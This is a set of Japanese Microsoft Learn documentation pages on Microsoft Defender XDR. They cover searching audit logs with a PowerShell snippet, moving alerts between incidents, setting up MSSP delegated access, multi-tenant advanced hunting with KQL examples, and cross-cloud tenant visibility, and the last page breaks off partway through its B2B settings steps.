# Microsoft Learn — Microsoft Defender・Windows ネットワークセキュリティ / Defender XDR・Exposure Management (part 4)

Source: https://learn.microsoft.com/ja-jp/
Pages in this file: 74

---

<!-- MSL-PAGE {"url":"defender-xdr/microsoft-xdr-auditing"} -->
## Microsoft Defender XDRのイベントの監査ログを検索する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/microsoft-xdr-auditing
- Summary: 監査ログを使用して、調査に役立つMicrosoft Defender XDRアクティビティを検索する方法について説明します。

監査ログは、Microsoft 365 サービス全体の特定のアクティビティを調査するのに役立ちます。 Microsoft Defender ポータルでは、Microsoft Defender XDRアクティビティとMicrosoft Defender for Endpointアクティビティが監査されます。

監査対象の活動の一部は以下の通りです:

- データ保持設定の変更
- 高度な機能の変更
- 侵害のインジケーターの作成
- デバイスの分離
- セキュリティ ロールの追加/編集/削除
- カスタム検出ルールの作成と編集
- インシデントにユーザーを割り当てる

監査対象となるMicrosoft Defender活動の完全なリストについては、「Microsoft Defender アクティビティ」および「Microsoft Defender for Endpoint アクティビティ」をご覧ください。

Microsoft Defenderの監査は自動的に有効になります。 監査された機能は、監査ログに自動的に記録されます。 監査では、GCC 環境から監査ログを収集することもできます。

### 前提条件

監査ログにアクセスするには、Exchange Onlineの **[監査ログの表示のみ]** または **[監査ログ]** ロールが必要です。 既定では、これらのロールはコンプライアンス管理ロール グループと組織管理ロール グループに割り当てられます。

注:

Office 365 および Microsoft 365 のグローバル管理者は自動的に、組織管理役割グループのメンバーとして Exchange Online に追加されます。

Microsoft Defenderは[Microsoft Purview監査ソリューション](https://learn.microsoft.com/ja-jp/purview/audit-solutions-overview)を使用しています。 Microsoft Defender ポータルで監査データを確認するには、Microsoft Purview ポータルで監査を有効にする必要があります。 詳細については、「[監査のオンとオフを切り替える](https://learn.microsoft.com/ja-jp/purview/audit-log-enable-disable)」を参照してください。

重要

グローバル管理者は高い特権を持つロールであり、既存のロールを使用できないシナリオに限定する必要があります。 Microsoft では、アクセス許可が可能な限りで少ないロールを使用することをお勧めします。 アクセス許可が低いアカウントを使用すると、organizationのセキュリティが向上します。

### 監査ログの検索

監査ログはMicrosoft DefenderポータルやMicrosoft Purview コンプライアンス ポータルから検索できます。 コンプライアンスポータルの詳細な手順については、 [コンプライアンスポータル内の監査ログ](https://learn.microsoft.com/ja-jp/purview/audit-new-search)検索をご覧ください。 監査ログ レコードの保持は、Microsoft Purview の保持ポリシーに基づいています。 詳細については、「[監査ログ保持ポリシーを管理する](https://learn.microsoft.com/ja-jp/purview/audit-log-retention-policies)」を参照してください。

監査ログを検索するには、次の手順に従います。

1. [Microsoft Defenderポータルの監査ページ](https://security.microsoft.com/auditlogsearch)にアクセスしてください。 また、 [Purviewコンプライアンスポータル](https://purview.microsoft.com) を開き「 **監査**」を選択することもできます。

    [Image: Microsoft Defender XDRの統合監査ログ ページのスクリーンショット]
2. [ **新しい検索** ] ページで、監査するアクティビティ、日付、ユーザーをフィルター処理します。
3. [**検索**] を選択します

    [Image: Microsoft Defender XDRの統合監査ログ検索オプションのスクリーンショット]
4. さらに詳しく分析するために、結果を Excel にエクスポートします。

詳細な手順については、「 [コンプライアンス ポータルで監査ログを検索する」を](https://learn.microsoft.com/ja-jp/purview/audit-new-search)参照してください。

監査ログの記録がどれくらいの期間保持されるかは、Microsoft Purviewの保持ポリシーによって異なります。 詳細は [「監査ログ保持ポリシーの管理](https://learn.microsoft.com/ja-jp/purview/audit-log-retention-policies)」をご覧ください。

### Microsoft Defender XDR の監査ログ アクティビティ リファレンス

Microsoft 365監査ログでMicrosoft Defenderのユーザーおよび管理者の活動に記録されているすべてのイベント一覧は、以下をご覧ください:

- [監査ログにおけるMicrosoft Defenderのカスタム検出活動](https://learn.microsoft.com/ja-jp/purview/audit-log-activities#microsoft-defender-xdr-custom-detection-activities)
- [監査ログにおけるMicrosoft Defenderのインシデント活動](https://learn.microsoft.com/ja-jp/purview/audit-log-activities#microsoft-defender-xdr-custom-detection-activities)
- [監査ログにおけるMicrosoft Defenderの抑制ルール活動](https://learn.microsoft.com/ja-jp/purview/audit-log-activities#microsoft-defender-xdr-suppression-rule-activities)

### Microsoft Defender for Endpoint の監査ログ アクティビティ リファレンス

Microsoft 365の監査ログは、Defender for Endpointにおけるユーザーおよび管理者の活動を記録します。 詳細については、以下を参照してください。

- [監査ログの Defender for Endpoint の全般設定アクティビティ](https://learn.microsoft.com/ja-jp/purview/audit-log-activities#microsoft-defender-for-endpoint-general-settings-activities)
- [監査ログの Defender for Endpoint のインジケーター設定アクティビティ](https://learn.microsoft.com/ja-jp/purview/audit-log-activities#microsoft-defender-for-endpoint-indicator-settings-activities)
- [監査ログの Defender for Endpoint での応答アクション アクティビティ](https://learn.microsoft.com/ja-jp/purview/audit-log-activities#microsoft-defender-for-endpoint-reponse-actions-activities)
- [監査ログ内の Defender for Endpoint におけるロール設定アクティビティ](https://learn.microsoft.com/ja-jp/purview/audit-log-activities#microsoft-defender-for-endpoint-roles-settings-activities)

### PowerShell スクリプトを使用してイベントを検索する

以下のPowerShellコードスニペットを使ってMicrosoft Defender XDRイベントの検索をOffice 365管理APIに検索できます。 スクリプトはExchange Online PowerShellに接続し、リモートセッションを確立し、統一監査ログで指定されたレコードタイプと日付範囲を検索します。

注:

このスクリプトを実行する前に、必要なレコードタイプの値を特定してください。 レコードの種類の値については、 [監査ログ アクティビティ](https://learn.microsoft.com/ja-jp/purview/audit-log-activities) の API 列を参照してください。

```PowerShell
$cred = Get-Credential
$s = New-PSSession -ConfigurationName microsoft.exchange -ConnectionUri https://outlook.office365.com/powershell-liveid/ -Credential $cred -Authentication Basic -AllowRedirection 
Import-PSSession $s
Search-UnifiedAuditLog -StartDate 2023/03/12 -EndDate 2023/03/20 -RecordType <ID>
```

注:

レコードの種類の値については、 [監査ログ アクティビティ](https://learn.microsoft.com/ja-jp/purview/audit-log-activities) の API 列を参照してください。

詳細については、「[PowerShell スクリプトを使用して監査ログを検索する」を](https://learn.microsoft.com/ja-jp/purview/audit-log-search-script)参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/move-alert-to-another-incident"} -->
## Microsoft Defenderポータル(Legacy)でアラートをインシデントから別のインシデントへ移動させる - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/move-alert-to-another-incident
- Summary: Microsoft Defender ポータルでインシデントからアラートをデタッチし、誤った相関関係や見逃した相関関係を修正し、別の (新規または既存の) インシデントにアラートをアタッチして、セキュリティ上の脅威をより効果的に調査および修復する方法について説明します。

Note

この記事では、Microsoft Defenderポータルにおけるレガシーインシデントの体験について説明します。 インシデントケースはプレビュー段階であり、インシデント管理に推奨される経験です。 レガシーインシデント体験はこのプレビュー中も引き続き利用可能です。 推奨されるインシデントケースの体験については、[Microsoft Defenderポータルの「アラートをあるインシデントケースから別の](https://learn.microsoft.com/ja-jp/defender-xdr/move-alert-to-another-incident-case)ケースへ移動する」をご覧ください。

Microsoft Defenderは既に高度な相関メカニズムを使用していますが、特定のアラートが特定のインシデントに属しているかどうかを異なる方法で決定する必要がある場合があります。 このような場合は、あるインシデントからアラートをデタッチし、別のインシデントにアタッチできます。 すべてのアラートはインシデントに属している必要があるため、アラートを別の既存のインシデントにアタッチするか、その場で作成した新しいインシデントにアタッチする必要があります。

この記事では、あるインシデントから別のインシデントにアラートを移動する方法について説明します。

### 前提条件

インシデント間でアラートを移動する前に、以下の権限を持っていることを確認してください:

- ユーザーには、インシデント キューを表示するためのアクセス許可が必要です。
- ユーザーは、インシデント間で移動するすべてのアラートに対する読み取りと書き込みのアクセス許可を持っている必要があります。

### パネルにアクセスしてアラートを移動する

**移動アラートを別のインシデントパネルに**開く方法はたくさんあります。 アラートに対して選択またはアクションを実行できる任意の場所からアクセスできます。 例:

次のいずれかの場所で、行の先頭にあるチェック ボックスをオンにして、1 つ以上のアラートを選択します。 1 つ以上のアラートがマークされると、ツール バー **に [アラートを別のインシデントに移動** ] ボタンが表示されます。

- **インシデント** キュー。 特定のインシデントを展開して、含まれるアラートを表示します。
- インシデント詳細ページの**アラート**タブ。
- **アラート** キュー

また、アラートの詳細ページの詳細パネルには、[アラートを **別のインシデントに移動** する] ボタンが常に表示されます。

### 移動するアラートを選択します

移動したいアラートを選択し、移動パネルを開くには、以下の手順に従ってください:

1. インシデント キュー、 **インシデント** の詳細ページの [ **アラート** ] タブ、 **アラート** キュー、またはアラートの詳細ページを開きます。
2. キュー内の各行の先頭にあるチェックボックスをオンにして、移動する 1 つ以上のアラートを選択します。 1 つ以上のアラートがマークされると、ツール バー **に [アラートを別のインシデントに移動** ] ボタンが表示されます。

    [Image: キューからアラートを選択して別のインシデントに移動するスクリーンショット。]
3. ツール バーから [ **アラートを別のインシデントに移動** する] を選択します。 ポップアップ パネルが開きます。 1 つのアラートのみを選択した場合、パネルには [ **アラートを別のインシデントに移動する**] というラベルが付きます。 2 つ以上のアラートを選択した場合は、[ **複数のアラートを別のインシデントに移動する**] というラベルが付きます。 それ以外の点では、フライアウトパネルは同じです。
4. アラートまたはアラートが別の既存のインシデントに属している場合は、[ **既存のインシデントにリンク**する] を選択します。 それ以外の場合は、[ **新しいインシデントの作成**] を選択します。 アラートはインシデントに属している必要があります。

#### 1 件または複数のアラートを既存のインシデントに移動する

選択したアラートを既存のインシデントに移動するには、次の手順を実行します。

1. [ **既存のインシデントにリンク]** を選択した場合は、選択した直後に新しいテキスト フィールド [ **インシデント名] または [ID**] が表示されます。 アラートを関連付けるインシデントの名前または ID 番号を入力します。 入力すると、使用可能なインシデントの一覧が動的に表示され、入力内容によってフィルター処理されます。 一覧に目的のファイルが表示されたら、それを選択します。

    [Image: アラートを移動する既存のインシデントを選択するスクリーンショット。]
2. [ **コメント** ] フィールドに、アラートを移動する理由を説明するコメントを入力します。

    [Image: アラートを移動する理由を説明するコメントを追加したスクリーンショット。]
3. 事前定義されたオプションのいずれかを選択して、アラートを移動する理由についてフィードバックを入力してください。 フィードバックを提供することは、Microsoftが将来的にアラートの相関性を向上させるのに役立ちます。
4. パネルの下部にある **[保存] を** 選択して移動を実行します。

#### 1 件または複数のアラートを新しいインシデントに移動する

選択したアラートの新しいインシデントを作成するには、次の手順に従います。

1. [ **新しいインシデントの作成**] を選択した場合は、アラートを移動する理由を説明するコメントを入力します。
2. 事前定義されたオプションのいずれかを選択して、アラートを移動する理由についてフィードバックを入力してください。 フィードバックを提供することは、Microsoftが将来的にアラートの相関性を向上させるのに役立ちます。
3. パネルの下部にある **[保存] を** 選択して移動を実行します。

    [Image: アラートを移動する新しいインシデントを選択するスクリーンショット。]

    移動が保存されると、移動したアラートを含む新しいインシデントが作成されます。 インシデントには、アラートまたはアラートの名前に基づいて自動的に名前が付けられます。

### 移動されたアラートのアクティビティ ログ エントリを確認する

アラートがインシデントと関連付けられると、アラートと関連付けられたことを証明するメッセージがインシデントのアクティビティ ログに書き込まれます。 このメッセージは、次のいずれかの状況で書き込まれます。

- アラートが作成され、新しいインシデントまたは既存のインシデントと自動的に関連付けられます。
- アラートは、あるインシデントから別のインシデントに移動されます。 宛先インシデントのログにメッセージが表示されます。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/move-alert-to-another-incident-case"} -->
## Microsoft Defenderポータルでアラートを一つのインシデントケースから別のケースへ移動させる - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/move-alert-to-another-incident-case
- Summary: Microsoft Defenderポータルでアラートを一つのインシデントケースから別のケースへ移動させ、アラートの相関を修正する方法を学びましょう。

インシデントケースは、アラートの相関をグループ関連アラートの一つのケースにまとめて用います。 アラートが誤ったインシデントケースに関連している場合は、そのアラートを別のインシデントケースに移動させ、分析者が正しい文脈で調査し対応できるようにします。

アラートを移動する際は、その変更を説明するコメントを追加しなければなりません。 また、誤った相関タイプや無関係なエンティティについてMicrosoftにフィードバックを提出することで、アラートの相関性を改善することもできます。

Note

インシデントケースは、Microsoft Defenderポータルでのインシデント管理に推奨される経験です。 レガシーインシデント体験は引き続き利用可能です。

### Prerequisites

開始する前に次の点を確認します。

- テナントはMicrosoft Defenderポータルにオンボーディングされています。
- Defenderポータルでインシデントケースにアクセスできます。
- **Security Data Manage** の Microsoft Defender 統合 RBAC アクセス許可を所有しています。
- 移動したいアラートと、現在および目的地のインシデントケースの両方にアクセスできます。

インシデントケースの権限設定とスコープ設定は、レガシーインシデント体験と同じ権限モデルに従っています。 アラートは割り当てられたデータソースと範囲に含まれるインシデントケース間でのみ移動可能です。

詳細については、「[Microsoft Defender統合ロールベースのアクセス制御 (RBAC)」を](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)参照してください。

### アラートを別の事件ケースに移動させる

1. [Microsoft Defender ポータル](https://security.microsoft.com)にサインインします。
2. **[Cases]** (ケース) を選択します。
3. **インシデント**を選択してください。
4. 移動したいアラートを含むインシデントケースを開きます。
5. **アーティファクト**の中で**アラート**を選択してください。
6. 移動したいアラートを選択します。
7. 別の **インシデントへの移動**アラートを選択してください。

    [Image: 選択したアラートと、Microsoft Defender ポータル内の別のインシデント アクションへの移動アラートを示すスクリーンショット。]
8. アラートを移動させたいインシデントケースを検索して選択してください。

    [Image: Microsoft Defender ポータル内の別のインシデント ペインへの移動アラートを示すスクリーンショット。]
9. **コメント**欄に、なぜアラートを移動させるのかを説明するコメントを入力してください。
10. 「**この相関変更についてMicrosoftにフィードバックを提出**する」欄で、相関変化に関するフィードバックを提供してください。

    選択できるオプションは次のとおりです。

    - 誤った相関タイプ。
    - 現在の相関関係とは無関係なエンティティたち。
11. **保存**を選びます。

アラートは選択したインシデントケースに移動します。 アラートは元のインシデントケースから削除され、宛先インシデントケース調査コンテキストの一部となります。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mssp-access"} -->
## マネージド セキュリティ サービス プロバイダー (MSSP) アクセスを提供する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mssp-access
- Summary: ロールベースのアクセス制御とMicrosoft Entra ID ガバナンスを使用して、マネージド セキュリティ サービス プロバイダー (MSSP) にMicrosoft Defenderへの委任されたアクセス権を付与する方法について説明します。

重要

この記事の一部の情報は、市販される前に大幅に変更される可能性があるプレリリース製品に関するものです。 Microsoft は、ここで提供されるいかなる情報に関して、明示または黙示を問わず、いかなる保証も行いません。

重要

この記事の手順では、[管理のスコープ内のユーザーごとに](https://learn.microsoft.com/ja-jp/entra/id-governance/licensing-fundamentals#how-can-i-license-usage-of-microsoft-entra-id-governance-features-for-business-guests)少なくとも Microsoft Entra ID P2 を必要とする機能を使用します。

マルチテナント委任アクセス ソリューションを実装するには、次の手順を実行します。

1. Microsoft Defender ポータルを使用して Defender for Endpoint の[ロールベースのアクセス制御](https://learn.microsoft.com/ja-jp/defender-endpoint/rbac)を有効にし、Microsoft Entra グループに接続します。
2. Microsoft Entra ID ガバナンス内[の外部ユーザーのエンタイトルメント管理](https://learn.microsoft.com/ja-jp/azure/active-directory/governance/entitlement-management-external-users)を構成して、アクセス要求とプロビジョニングを有効にします。
3. [Microsoft Myaccess](https://learn.microsoft.com/ja-jp/azure/active-directory/governance/entitlement-management-request-approve) でアクセス要求と監査を管理します。

### Microsoft Defender ポータルでMicrosoft Defender for Endpointでロールベースのアクセス制御を有効にする {#enable-role-based-access-controls-in-microsoft-defender-for-endpoint-in-microsoft-365-defender-portal}

1. **顧客Microsoft Entra ID: グループで MSSP リソースのアクセス グループを作成する**

    これらのグループは、Microsoft Defender ポータルの Defender for Endpoint で作成するロールにリンクされています。 これらのアクセスグループを作成するには、顧客のADテナント内で3つのグループを作成します。 この例のアプローチでは、次のグループを作成します。

    - 階層 1 アナリスト
    - 階層 2 アナリスト
    - MSSP アナリスト承認担当者
2. Microsoft Defender ポータルのロールとグループにある Customer Defender for Endpoint で、適切なアクセス レベル用の Defender for Endpoint ロールを作成します。

    顧客向け Microsoft Defender ポータルで RBAC を有効にするには、セキュリティ管理者権限を持つユーザー アカウントで、**アクセス許可 &gt; エンドポイントのロール & グループ &gt; ロール** に移動します。

    [Image: Microsoft Defender ポータルでの MSSP アクセスの詳細]

    次に、MSSP SOC レベルのニーズを満たす RBAC ロールを作成します。 "割り当てられたユーザー グループ" を使用して、作成されたユーザー グループにこれらのロールをリンクします。

    次の 2 つのロールが考えられます。

    - **階層 1 アナリスト** ライブ応答を除くすべてのアクションを実行し、セキュリティ設定を管理します。
    - **階層 2 アナリスト**[ライブ応答](https://learn.microsoft.com/ja-jp/defender-endpoint/live-response)に追加された階層 1 の機能。

    詳細については、「 [ロールベースのアクセス制御を使用したポータル アクセスの管理](https://learn.microsoft.com/ja-jp/defender-endpoint/rbac)」を参照してください。

### ガバナンス アクセス パッケージを構成する

1. **顧客の Microsoft Entra ID: Identity Governance で MSSP を接続済み組織に追加する**

    MSSP を接続された組織として追加すると、MSSP はアクセスを要求し、そのプロビジョニングを受けることができます。

    MSSPを接続組織として追加するには、顧客ADテナントでIdentity Governance: Connected organizationにアクセスしてください。 新しい組織を追加し、テナント ID またはドメインで MSSP Analyst テナントを検索します。 MSSP アナリスト用に別の AD テナントを作成することをお勧めします。
2. **Customer Microsoft Entra ID: Identity Governance でリソース カタログを作成する**

    リソース カタログは、顧客 AD テナントで作成されたアクセス パッケージの論理コレクションです。

    リソースカタログを作成するには、顧客のADテナントでIdentity Governance: Catalogsにアクセスし、 **新しいカタログ**を追加してください。 この例では、 **MSSP Accesses** と呼びます。

    [Image: Microsoft Defender ポータルの新しいカタログ]

    詳細については、「 [リソースのカタログを作成する](https://learn.microsoft.com/ja-jp/azure/active-directory/governance/entitlement-management-catalog-create)」を参照してください。
3. **MSSP リソース用のアクセス パッケージを作成する 顧客の Microsoft Entra ID: ID 管理**

    アクセス パッケージは、要求者が承認時に付与する権限とアクセスのコレクションです。

    アクセスパッケージを作成するには、カスタマーADテナントでIdentity Governance: Access Packagesにアクセスし、 **New Access Package**を追加してください。 MSSP 承認者と各アナリスト層のアクセス パッケージを作成します。 たとえば、次の階層 1 アナリスト構成では、次のようなアクセス パッケージが作成されます。

    - 新しい要求を承認するには、AD グループ **MSSP アナリスト承認者** のメンバーが必要です
    - SOC アナリストがアクセス拡張機能を要求できる年次アクセス レビューがある
    - MSSP SOC テナント内のユーザーのみが要求できます
    - アクセスの自動有効期限は 365 日後です

    [Image: Microsoft Defender ポータルの新しいアクセス パッケージの詳細]

    詳細については、「 [新しいアクセス パッケージを作成する](https://learn.microsoft.com/ja-jp/azure/active-directory/governance/entitlement-management-access-package-create)」を参照してください。
4. **顧客のMicrosoft Entra IDから MSSP リソースへのアクセス要求リンクを提供する: ID ガバナンス**

    マイ アクセス ポータル のリンクは、MSSP SOC アナリストが MSSP アクセス パッケージ経由でアクセスを要求するために使用します。 [マイ アクセス要求] リンクは永続的です。つまり、新しいアナリストのために時間の経過と同時に再利用できます。 アナリストのリクエストは、**MSSPアナリスト承認担当者**の承認待ちキューに追加されます。

    [Image: Microsoft Defender ポータルのアクセス プロパティ]

    [マイ アクセス要求] リンクは、各アクセス パッケージの概要ページにあります。

### MSSP アクセス要求を管理する

1. 顧客または MSSP myaccess でアクセス要求を確認および承認します。

    アクセス要求は、MSSP アナリスト承認者グループのメンバーによって、顧客のマイ アクセスで管理されます。

    アクセスリクエストを確認し承認するには、 `https://myaccess.microsoft.com/@<Customer Domain>`を使ってお客様のmyaccessにアクセスしてください。

    例: `https://myaccess.microsoft.com/@M365x440XXX.onmicrosoft.com#/`
2. UI の [承認] セクションで要求 **を承認** または拒否します。

    この時点で、アナリスト アクセスがプロビジョニングされ、各アナリストは顧客のMicrosoft Defender ポータルにアクセスできる必要があります。

    `https://security.microsoft.com/?tid=<CustomerTenantId>` には、割り当てられたアクセス許可とロールがあります。

ヒント

さらに詳しく知りたいですか？ Tech Community 内の Microsoft Security コミュニティにご参加ください: 「[Microsoft Defender XDR Tech Community](https://techcommunity.microsoft.com/t5/microsoft-365-defender/bd-p/MicrosoftThreatProtection)」。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-advanced-hunting"} -->
## Microsoft Defender のマルチテナント管理における高度なハンティング - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-advanced-hunting
- Summary: Microsoft Defenderマルチテナント管理の高度なハンティングについて学習する

マルチテナント管理Microsoft Defender高度なハンティングを使用すると、複数のテナントとワークスペース間の電子メール、データ、デバイス、アカウントの侵入試行と侵害アクティビティを事前に検出できます。 Microsoft Sentinel ワークスペースを持つ複数のテナントがMicrosoft Defender ポータルにオンボードされている場合は、セキュリティ情報とイベント管理 (SIEM) データと、複数のテナントとワークスペースにまたがる拡張検出と応答 (XDR) データを検索します。

マルチテナントの高度なハンティングでは、テナントごとに複数のワークスペースがプレビュー機能としてサポートされます。

### Quotas

マルチテナント環境では、高度なハンティング クエリは、合計で最大 50,000 レコードを返すことができます。 各テナントの結果セットの上限は、50,000 をクエリ対象のテナント数で割った値です。

高度なハンティングのサービス制限の詳細については、「高度 [なハンティング クォータについて」を参照](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-limits#understand-advanced-hunting-quotas-and-usage-parameters)してください。

### テナント間クエリを実行する

マルチテナント管理の **[高度なハンティング** ] ページで、既にアクセスできる任意のクエリを実行できます。

1. [クエリ] タブに一覧表示されている **クエリ** は、テナントによってフィルター処理されます。 テナントを選択して、各テナントで使用可能なクエリを表示します。
2. クエリ エディターでクエリを読み込み、テナント セレクターを選択して、クエリを実行するテナントとワークスペースを指定します。

    [Image: テナント間の Microsoft Defender XDR の高度なハンティング クエリ ページのスクリーンショット]
3. 開いたサイド ウィンドウで、クエリに含めるテナントを選択します。 各テナントは、1 つのワークスペースをサポートします。 テナントの Defender ポータルにオンボードされているワークスペースが複数ある場合は、[選択内容の **編集** ] を選択して、使用するワークスペースを選択します。

    [Image: Microsoft Defender XDR のクロステナント高度なハンティング クエリのサイド ペインのスコープのスクリーンショット]

    複数のテナントを選択すると、クエリは各テナントで個別に実行され、結合された結果が 1 つのテーブルに表示されます。 たとえば、以下のサンプル クエリ (`DeviceEvents | take 10`) では、テナントごとに 10 個の結果が返され、合計は 10 に、選択したテナントの数が乗算されます。
4. 完了したら、[ **適用**&gt;**クエリの実行**] を選択します。

    [Image: Microsoft Defender XDR の Ross テナントにおける高度なハンティング クエリのスコープ列のスクリーンショット]

    クエリ結果には **TenantId** という名前の列が含まれます。 複数のワークスペースを使用している場合、この列の値にはテナント ID ではなくワークスペース ID が表示されます。 このような場合は、クエリを使用して、結果の列の名前を **TenantId** から **WorkspaceId** に変更して、読みやすくすることをお勧めします。 例えば次が挙げられます。

    ```kusto
    DeviceEvents
    | take 10
    | project TenantId = WorkspaceID
    ```

    または、同じテナント内の複数のワークスペースに対してクエリを実行するには、次のようなクエリを使用します。

    ```kusto
    Usage
    | union workspace("WorkpaceA").Usage
    | take 10
    ```

重要

`adx(x)` 演算子を使用して複数のテナント間でクエリを実行すると、テナントごとに個別の ADX クエリが実行され、集計され、重複した結果が返される可能性があります。 テナントの結果を ADX データと結合する必要がある場合にのみ、複数のテナントで `adx(x)` 演算子を使用します。 高度なハンティングでの ADX の詳細については、「[Microsoft Sentinel関数、保存されたクエリ、およびカスタム ルールを使用](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-defender-use-custom-rules#use-adx-operator-for-azure-data-explorer-queries)する」を参照してください。

Microsoft Defender XDRでの高度なハンティングの詳細については、「Microsoft Defender XDRで[高度なハンティングを使用して脅威を事前に検出](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-overview)する」を参照してください。

### ワークスペース間クエリを実行する

同じテナント内の複数のワークスペース間でクエリを実行するには、 [workspace( ) 式](https://learn.microsoft.com/ja-jp/azure/azure-monitor/logs/cross-workspace-query#query-across-log-analytics-workspaces-using-workspace)を使用し、ワークスペース識別子をクエリの引数として使用して、別のワークスペース内のテーブルを参照します。

[Azure Lighthouse を](https://learn.microsoft.com/ja-jp/azure/lighthouse/overview)使用して、他のテナント ワークスペースへのアクセス許可をテナントに付与する場合は、テナントとワークスペースの両方でクエリを実行することもできます。 これを行うには、 **テナント スコープ** セレクターでテナントを 1 つだけ選択します。 次に、クエリで `workspace()` 式を使用して、他のテナントでクエリを実行する他のワークスペースの名前を呼び出します。 たとえば、テナントとワークスペースの名前を次に示します。

- **TenantA**: *WorkspaceA1*、 *WorkspaceA2*
- **TenantB**: *WorkspaceB1*、 *WorkspaceB2*

*また、WorkspaceA1* と *WorkspaceB1* の両方でクエリを実行する場合は、**テナント スコープ** セレクターで **TenantA** と **WorkspaceA1** を選択します。 次に、クエリで `workspace()` 演算子を使用して *WorkspaceB2* を呼び出します。 例えば次が挙げられます。

```kusto
union workspace("WorkspaceB2").Usage, Usage
| where TimeGenerated > ago(1d)
| summarize TotalRecords = count() by Workspace = TenantId
```

*WorkspaceA1* と *WorkspaceB2* の両方から結果が表示されます。

詳細については、「複数の[ワークスペースのクエリ](https://learn.microsoft.com/ja-jp/azure/sentinel/extend-sentinel-across-workspaces-tenants#query-multiple-workspaces)」および「[Azure Lighthouse を使用してテナント間でワークスペースを管理する」を](https://learn.microsoft.com/ja-jp/azure/sentinel/extend-sentinel-across-workspaces-tenants#manage-workspaces-across-tenants-using-azure-lighthouse)参照してください。

Note

複数のワークスペースに同じ名前の異なるスキーマを持つテーブルがあり、同じクエリで使用する場合は、ワークスペース演算子を使用して、必要なテーブルを一意に識別する必要があります。

### スキーマ テーブルを表示する

[高度なハンティング スキーマ テーブル](https://learn.microsoft.com/ja-jp/defender-xdr/advanced-hunting-schema-tables)は、高度なハンティング ページの左側のペインにある **Schema** タブで表示できます。

スキーマ リストは、右上のテナント セレクターで選択されているテナントに関係なく、すべてのテナントのすべてのテーブルの統合ビューです。

つまり、ここに表示される一部のテーブルは、カスタム Microsoft Sentinel テーブルなど、一部のテナントでのみクエリに使用できる可能性があります。

### カスタム検出ルールの表示と管理

また、[カスタム検出ルール] ページで、複数のテナントからカスタム検出ルールを管理することもできます。

#### テナント別のカスタム検出ルールを表示する

1. カスタム検出ルールを表示するには、Microsoft Defender マルチテナント管理の [［カスタム検出ルール］ページ](https://mto.security.microsoft.com/v2/custom_detection) に移動します。
2. **[テナント名**] 列を表示して、検出規則の対象となるテナントを確認します。

    [Image: Microsoft Defender XDRマルチテナント カスタム検出ページのスクリーンショット。]

特定のテナントのカスタム検出ルールのみを表示するには、[ **フィルター**] を選択し、テナントまたはテナントを選択し、[適用] を選択 **します**。

カスタム検出ルールの詳細については、「 [カスタム検出の概要](https://learn.microsoft.com/ja-jp/defender-xdr/custom-detections-overview)」を参照してください。

#### カスタム検出ルールを管理する

Microsoft Defender マルチテナント管理から、検出ルールを**実行**、**無効化**、および**削除**できます。

検出ルールを管理するには:

1. Microsoft Defender マルチテナント管理で、[\[カスタム検出ルール\] ページ](https://mto.security.microsoft.com/v2/custom_detection) に移動してください。
2. 管理する検出ルールを選択します。

    1 つの検出ルールを選択すると、検出ルールの詳細が表示されたポップアップ パネルが開きます。

    [Image: Microsoft Defender XDRカスタム検出ルールの詳細ページのスクリーンショット]
3. [**検出ルールを開く**] を選択して、[Microsoft Defender ポータル](https://security.microsoft.com)の特定のテナントの新しいタブでこのルールを表示します。 詳細については、「 [カスタム検出ルール](https://learn.microsoft.com/ja-jp/defender-xdr/custom-detection-rules)」を参照してください。
<!-- /MSL-PAGE -->

---

<!-- MSL-PAGE {"url":"defender-xdr/mto-cross-cloud"} -->
## 他の Microsoft クラウド環境でテナントを管理する - Microsoft Defender XDR

- Source: https://learn.microsoft.com/ja-jp/defender-xdr/mto-cross-cloud
- Summary: Microsoft Defender のマルチテナント管理が、GCC High テナントおよび DoD テナントによる Microsoft GCC および商用クラウド環境のテナントの表示と管理のためのクロスクラウドの可視性をどのようにサポートするかについて説明します。

重要

この記事の一部の情報は、市販される前に大幅に変更される可能性があるプレリリース製品に関するものです。 Microsoft は、ここに記載されている情報に関して、明示または黙示を問わず、一切の保証を行いません。

Microsoft Defenderのマルチテナント管理では、クラウド間の可視性を通じて他のクラウド環境のテナントを表示するための政府機関向けクラウド環境がサポートされています。 政府機関のクラウド環境で運用するセキュリティ運用チームは、他のクラウド環境のテナントを含むセキュリティ運用全体を 1 つのウィンドウで管理できるようになりました。

クラウド間の可視性により、GCC High および DoD マルチテナントのお客様は、Microsoft GCC と商用クラウド環境のテナントを表示および管理できます。

### 前提条件

クラウド間の可視性は、該当する [ライセンス要件](https://learn.microsoft.com/ja-jp/defender-xdr/usgov#licensing-requirements)を持つ政府機関のお客様が利用できます。

さらに、**Microsoft Entraのテナント設定によるTrustマルチファクター認証**が正しく設定されており、Microsoft商用クラウド環境でテナントに正常にアクセスできるようにしてください。 MFA を構成するには、「 [MFA とデバイスの要求の受信信頼設定を変更する](https://learn.microsoft.com/ja-jp/entra/external-id/cross-tenant-access-settings-b2b-collaboration#to-change-inbound-trust-settings-for-mfa-and-device-claims)」を参照してください。

#### B2Bコラボレーション設定の設定を整える

B2B コラボレーション設定を構成するには、次の手順に従います。

##### ホームテナント設定の設定

1. [Microsoft Entra 管理センター](https://entra.microsoft.com)にサインインします。
2. **ID &gt; 外部 ID &gt; テナント間アクセス設定** の順に移動し、**テナント間アクセス設定** を選択します。
3. **[組織の追加]** を選択します。 追加するorganizationのテナント ID を入力し、[**追加**] を選択します。

Note

既定では、B2B はテナントの既定の設定を継承します。

ホームテナントの設定を以下に設定してください:

1. 追加した組織に対して **[受信アクセス]** を選択します。
2. アクセスとユーザーについて、B2B コラボレーションを **ブロック** に設定します。
